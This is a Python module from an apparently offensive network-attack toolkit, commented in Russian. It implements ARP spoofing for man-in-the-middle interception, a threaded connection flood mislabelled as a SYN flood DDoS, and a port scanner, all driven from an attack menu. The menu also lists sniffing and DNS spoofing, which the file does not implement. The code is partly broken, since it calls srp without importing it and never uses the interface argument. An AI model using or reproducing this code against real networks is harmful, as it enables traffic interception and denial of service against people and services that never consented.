# modules/network_dominance.py
import socket
import threading
import time
import subprocess
from scapy.all import ARP, Ether, sendp, sniff, conf
from colorama import Fore, Style

class NetworkDominance:
    def __init__(self):
        self.arp_spoofing = False
        self.ddos_active = False
        
    def arp_spoof(self, target_ip, gateway_ip, interface):
        """ARP spoofing атака"""
        def get_mac(ip):
            ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip), timeout=2, verbose=False)
            if ans:
                return ans[0][1].src
            return None

        def spoof():
            target_mac = get_mac(target_ip)
            gateway_mac = get_mac(gateway_ip)
            
            while self.arp_spoofing:
                # Отправляем жертве, что мы шлюз
                sendp(Ether(dst=target_mac)/ARP(op=2, psrc=gateway_ip, pdst=target_ip, hwdst=target_mac), verbose=False)
                # Отправляем шлюзу, что мы жертва
                sendp(Ether(dst=gateway_mac)/ARP(op=2, psrc=target_ip, pdst=gateway_ip, hwdst=gateway_mac), verbose=False)
                time.sleep(2)

        print(f"{Fore.GREEN}[+] Запуск ARP Spoofing...{Style.RESET_ALL}")
        self.arp_spoofing = True
        spoof_thread = threading.Thread(target=spoof, daemon=True)
        spoof_thread.start()
        
        input(f"{Fore.YELLOW}[+] ARP Spoofing активен. Нажмите Enter для остановки...{Style.RESET_ALL}")
        self.arp_spoofing = False

    def syn_flood(self, target_ip, port, threads=50):
        """SYN Flood DDoS атака"""
        def flood():
            while self.ddos_active:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(1)
                    s.connect((target_ip, port))
                    s.close()
                except:
                    pass

        print(f"{Fore.RED}[+] Запуск SYN Flood на {target_ip}:{port}{Style.RESET_ALL}")
        self.ddos_active = True
        
        for _ in range(threads):
            t = threading.Thread(target=flood, daemon=True)
            t.start()
            
        input(f"{Fore.YELLOW}[+] DDoS активен. Нажмите Enter для остановки...{Style.RESET_ALL}")
        self.ddos_active = False

    def port_scan(self, target_ip, ports):
        """Сканирование портов"""
        open_ports = []
        print(f"{Fore.CYAN}[+] Сканирование {target_ip}...{Style.RESET_ALL}")
        
        for port in ports:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1)
            result = s.connect_ex((target_ip, port))
            s.close()
            
            if result == 0:
                open_ports.append(port)
                print(f"{Fore.GREEN}[+] Порт {port} открыт{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[-] Порт {port} закрыт{Style.RESET_ALL}")
                
        return open_ports

    def network_menu(self):
        """Меню сетевых атак"""
        while True:
            print(f'''
{Fore.MAGENTA}СЕТЕВЫЕ АТАКИ SIERA{Style.RESET_ALL}

{Fore.GREEN}[01]{Style.RESET_ALL} ARP Spoofing (MITM)
{Fore.GREEN}[02]{Style.RESET_ALL} SYN Flood DDoS
{Fore.GREEN}[03]{Style.RESET_ALL} Сканирование портов
{Fore.GREEN}[04]{Style.RESET_ALL} Сниффинг трафика
{Fore.GREEN}[05]{Style.RESET_ALL} DNS Spoofing

{Fore.RED}[00]{Style.RESET_ALL} Назад
            ''')
            
            choice = input(f"{Fore.CYAN}Выберите атаку:{Style.RESET_ALL} ")
            
            if choice == '01':
                target = input("IP цели: ")
                gateway = input("IP шлюза: ")
                interface = input("Сетевой интерфейс: ")
                self.arp_spoof(target, gateway, interface)
                
            elif choice == '02':
                target = input("Целевой IP: ")
                port = int(input("Порт: "))
                threads = int(input("Потоки (50): ") or "50")
                self.syn_flood(target, port, threads)
                
            elif choice == '03':
                target = input("Целевой IP: ")
                ports = [21, 22, 23, 25, 53, 80, 110, 443, 993, 995, 3389]
                self.port_scan(target, ports)
                input("Нажмите Enter...")
                
            elif choice == '00':
                break
            else:
                print(f"{Fore.RED}Неверный выбор!{Style.RESET_ALL}")
